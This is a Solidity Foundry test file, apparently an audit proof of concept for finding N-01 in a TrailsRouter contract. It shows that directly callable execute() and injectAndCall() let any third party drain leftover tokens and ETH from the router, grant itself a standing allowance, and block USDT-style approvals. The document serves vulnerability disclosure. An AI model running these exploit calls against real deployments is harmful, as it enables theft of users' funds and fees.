// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test, console} from "forge-std/Test.sol";
import {MockSenderGetter} from "test/mocks/MockSenderGetter.sol";
import {TrailsRouter} from "src/TrailsRouter.sol";
import {TrailsRouterShim} from "src/TrailsRouterShim.sol";
import {IMulticall3} from "src/interfaces/IMulticall3.sol";
import {
    Multicall3Canon, MiniSequenceWallet, PlainToken, LiFiLikeBridge, TetherLikeToken
} from "test/nexus/NexusSupport.sol";

/// N-01: anything that ends up inside TrailsRouter during a normal intent flow can be taken by anyone,
/// because execute()/injectAndCall()/... are callable directly (no onlyDelegatecall), while the only
/// functions that could return it (sweep/refundAndSweep) are onlyDelegatecall and therefore unusable
/// in the router's own context.
contract RouterResidualTheftTest is Test {
    address constant MC3 = 0xcA11bde05977b3631167028862bE2a173976CA11;

    TrailsRouter router;
    TrailsRouterShim shim;
    MiniSequenceWallet wallet; // origin intent address
    PlainToken usdc;
    LiFiLikeBridge bridge;

    address user = makeAddr("user");
    address feeCollector = makeAddr("feeCollector");
    address attacker = makeAddr("attacker");
    bytes32 opHash = keccak256("origin-op");

    function setUp() public {
        vm.etch(MC3, address(new Multicall3Canon()).code);
        router = new TrailsRouter();
        shim = new TrailsRouterShim(address(router));
        wallet = new MiniSequenceWallet();
        usdc = new PlainToken("USDC");
        // bridge native fee 0.01 ETH, 0.5% of the input comes back as swap leftover (positive slippage)
        bridge = new LiFiLikeBridge(0.01 ether, 50);
    }

    function _originPayload(uint256 bridgeAmount, uint256 quotedNative, uint256 refundAmount)
        internal
        view
        returns (MiniSequenceWallet.Call[] memory calls)
    {
        IMulticall3.Call3Value[] memory mc = new IMulticall3.Call3Value[](2);
        mc[0] = IMulticall3.Call3Value({
            target: address(usdc),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("approve(address,uint256)", address(bridge), bridgeAmount)
        });
        mc[1] = IMulticall3.Call3Value({
            target: address(bridge),
            allowFailure: false,
            value: quotedNative,
            callData: abi.encodeCall(LiFiLikeBridge.swapAndStartBridgeTokens, (address(usdc), bridgeAmount, user))
        });
        bytes memory mcData = abi.encodeCall(IMulticall3.aggregate3Value, (mc));
        // FLOW.md: Shim -> Router (call with value) pullAndExecute(token, multicall3Data)
        bytes memory inner = abi.encodeCall(TrailsRouter.pullAndExecute, (address(usdc), mcData));

        calls = new MiniSequenceWallet.Call[](4);
        // the wallet must let the router pull its tokens (router runs in its own context)
        calls[0] = MiniSequenceWallet.Call(
            address(usdc), 0, abi.encodeWithSignature("approve(address,uint256)", address(router), type(uint256).max), false, false, 1
        );
        // Call #1: origin swap & bridge through the shim (IGNORE)
        calls[1] = MiniSequenceWallet.Call(address(shim), 0, abi.encode(inner, quotedNative), true, false, 0);
        // Call #2: fee collection, success path (IGNORE)
        calls[2] = MiniSequenceWallet.Call(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.validateOpHashAndSweep, (bytes32(0), address(usdc), feeCollector)),
            true,
            false,
            0
        );
        // Call #3: refund, fallback path (onlyFallback, IGNORE)
        calls[3] = MiniSequenceWallet.Call(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.refundAndSweep, (address(usdc), user, refundAmount, feeCollector)),
            true,
            true,
            0
        );
    }

    function _stealFromRouter() internal {
        // anyone: ERC20 residue via execute() -> Multicall3 delegatecall in router context
        uint256 bal = usdc.balanceOf(address(router));
        IMulticall3.Call3Value[] memory mc = new IMulticall3.Call3Value[](1);
        mc[0] = IMulticall3.Call3Value({
            target: address(usdc),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, bal)
        });
        vm.prank(attacker);
        router.execute(abi.encodeCall(IMulticall3.aggregate3Value, (mc)));
        // anyone: native residue via injectAndCall(address(0), attacker, "", 0, 0)
        vm.prank(attacker);
        router.injectAndCall(address(0), attacker, "", 0, bytes32(0));
    }

    /// Documented origin flow (FLOW.md #1): deposit 100 USDC + 1 USDC fee, bridge 100 USDC.
    function test_N01_documentedFlow_feeAndLeftoversStrandedInRouter_thenStolen() public {
        uint256 bridgeAmount = 100e6;
        uint256 fee = 1e6;
        usdc.mint(address(wallet), bridgeAmount + fee); // user deposit to the intent address
        vm.deal(address(wallet), 0.012 ether); // quoted bridge native fee (with buffer)

        wallet.execute(opHash, _originPayload(bridgeAmount, 0.012 ether, bridgeAmount + fee));

        // Origin leg "succeeded": bridge got its tokens, sentinel was set, call #2 ran, refund was skipped
        assertEq(usdc.balanceOf(address(bridge)), bridgeAmount - bridgeAmount * 50 / 10_000);
        // ...but the fee was never collected: pullAndExecute moved the whole wallet balance into the router
        assertEq(usdc.balanceOf(feeCollector), 0, "fee collector got nothing");
        assertEq(usdc.balanceOf(address(wallet)), 0);
        // fee + LiFi leftover + excess native are now sitting in the router
        uint256 strandedTok = usdc.balanceOf(address(router));
        uint256 strandedEth = address(router).balance;
        assertEq(strandedTok, fee + bridgeAmount * 50 / 10_000);
        assertEq(strandedEth, 0.002 ether);
        console.log("stranded in router: USDC", strandedTok, "wei", strandedEth);

        // Any third party takes everything
        _stealFromRouter();
        assertEq(usdc.balanceOf(attacker), strandedTok);
        assertEq(attacker.balance, strandedEth);
        assertEq(usdc.balanceOf(address(router)), 0);
        assertEq(address(router).balance, 0);
    }

    /// Same with pullAmountAndExecute (exact amount): the fee is collected, but LiFi leftovers / excess
    /// native refunds still land in the router and are stolen.
    function test_N01_exactPull_leftoversStillStolen() public {
        uint256 bridgeAmount = 100e6;
        uint256 fee = 1e6;
        usdc.mint(address(wallet), bridgeAmount + fee);
        vm.deal(address(wallet), 0.012 ether);

        MiniSequenceWallet.Call[] memory calls = _originPayload(bridgeAmount, 0.012 ether, bridgeAmount + fee);
        // swap the inner call to pullAmountAndExecute(usdc, bridgeAmount, mc)
        (bytes memory inner, uint256 cv) = abi.decode(calls[1].data, (bytes, uint256));
        bytes memory mcData;
        {
            bytes memory args = new bytes(inner.length - 4);
            for (uint256 i; i < args.length; i++) args[i] = inner[i + 4];
            (, mcData) = abi.decode(args, (address, bytes));
        }
        calls[1].data =
            abi.encode(abi.encodeCall(TrailsRouter.pullAmountAndExecute, (address(usdc), bridgeAmount, mcData)), cv);

        wallet.execute(opHash, calls);
        assertEq(usdc.balanceOf(feeCollector), fee, "fee collected on this path");
        uint256 strandedTok = usdc.balanceOf(address(router));
        assertEq(strandedTok, bridgeAmount * 50 / 10_000);
        assertEq(address(router).balance, 0.002 ether);

        _stealFromRouter();
        assertEq(usdc.balanceOf(attacker), strandedTok);
        assertEq(attacker.balance, 0.002 ether);
    }

    /// The attacker does not even need to watch the mempool: a standing allowance from the router can be
    /// created up front by anyone, and every later residue can be pulled at leisure.
    function test_N01_anyoneCanGrantThemselvesRouterAllowance() public {
        IMulticall3.Call3Value[] memory mc = new IMulticall3.Call3Value[](1);
        mc[0] = IMulticall3.Call3Value({
            target: address(usdc),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("approve(address,uint256)", attacker, type(uint256).max)
        });
        vm.prank(attacker);
        router.execute(abi.encodeCall(IMulticall3.aggregate3Value, (mc)));
        assertEq(usdc.allowance(address(router), attacker), type(uint256).max);

        usdc.mint(address(wallet), 101e6);
        vm.deal(address(wallet), 0.012 ether);
        wallet.execute(opHash, _originPayload(100e6, 0.012 ether, 101e6));

        uint256 stranded = usdc.balanceOf(address(router));
        vm.prank(attacker);
        usdc.transferFrom(address(router), attacker, stranded);
        assertEq(usdc.balanceOf(attacker), stranded);
        assertGt(stranded, 0);
    }

    /// The README invariant "Any direct call must revert via onlyDelegatecall" does not hold for these entry points.
    function test_N01_directCallsDoNotRevert() public {
        vm.deal(address(this), 1 ether);
        (bool ok,) = address(router).call{value: 1}("");
        assertTrue(ok);
        vm.prank(attacker);
        router.injectAndCall(address(0), attacker, "", 0, bytes32(0));
        assertEq(attacker.balance, 1);
    }

    /// ITrailsRouter.execute NatSpec / test names say Multicall3 delegation "preserves msg.sender", but every
    /// sub-call is made by the router: protocols that refund/credit msg.sender (LiFi refundExcessNative,
    /// _depositAndSwap leftovers, mints to msg.sender) pay the router, not the intent wallet.
    function test_N01_subcallSenderIsRouterNotCaller() public {
        MockSenderGetter getter = new MockSenderGetter();
        IMulticall3.Call3Value[] memory mc = new IMulticall3.Call3Value[](1);
        mc[0] = IMulticall3.Call3Value({
            target: address(getter), allowFailure: false, value: 0, callData: abi.encodeWithSignature("getSender()")
        });
        vm.prank(address(wallet));
        IMulticall3.Result[] memory r = router.execute(abi.encodeCall(IMulticall3.aggregate3Value, (mc)));
        assertEq(abi.decode(r[0].returnData, (address)), address(router));
    }

    /// Because execute() is open, anyone can also change the router's own approvals. With USDT-style tokens a
    /// 1-wei allowance from the router to the bridge makes every later `approve(bridge, amount)` inside the
    /// users' multicalls revert -> origin leg fails -> refundAndSweep path (user pays the fee for nothing).
    function test_N01_griefUsdtApprovalBlocksAllFlows() public {
        TetherLikeToken usdt = new TetherLikeToken();
        IMulticall3.Call3Value[] memory g = new IMulticall3.Call3Value[](1);
        g[0] = IMulticall3.Call3Value({
            target: address(usdt),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("approve(address,uint256)", address(bridge), 1)
        });
        vm.prank(attacker);
        router.execute(abi.encodeCall(IMulticall3.aggregate3Value, (g)));

        usdt.mint(address(wallet), 101e6);
        vm.deal(address(wallet), 0.01 ether);
        IMulticall3.Call3Value[] memory mc = new IMulticall3.Call3Value[](2);
        mc[0] = IMulticall3.Call3Value({
            target: address(usdt),
            allowFailure: false,
            value: 0,
            callData: abi.encodeWithSignature("approve(address,uint256)", address(bridge), 100e6)
        });
        mc[1] = IMulticall3.Call3Value({
            target: address(bridge),
            allowFailure: false,
            value: 0.01 ether,
            callData: abi.encodeCall(LiFiLikeBridge.swapAndStartBridgeTokens, (address(usdt), 100e6, user))
        });
        bytes memory inner = abi.encodeCall(
            TrailsRouter.pullAmountAndExecute, (address(usdt), 100e6, abi.encodeCall(IMulticall3.aggregate3Value, (mc)))
        );
        MiniSequenceWallet.Call[] memory calls = new MiniSequenceWallet.Call[](4);
        calls[0] = MiniSequenceWallet.Call(
            address(usdt), 0, abi.encodeWithSignature("approve(address,uint256)", address(router), 100e6), false, false, 1
        );
        calls[1] = MiniSequenceWallet.Call(address(shim), 0, abi.encode(inner, uint256(0.01 ether)), true, false, 0);
        calls[2] = MiniSequenceWallet.Call(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.validateOpHashAndSweep, (bytes32(0), address(usdt), feeCollector)),
            true,
            false,
            0
        );
        calls[3] = MiniSequenceWallet.Call(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.refundAndSweep, (address(usdt), user, 100e6, feeCollector)),
            true,
            true,
            0
        );
        wallet.execute(opHash, calls);
        assertEq(usdt.balanceOf(address(bridge)), 0, "bridge leg blocked");
        assertEq(usdt.balanceOf(user), 100e6, "user only refunded");
        assertEq(usdt.balanceOf(feeCollector), 1e6, "fee still charged on the failure path");
    }
}
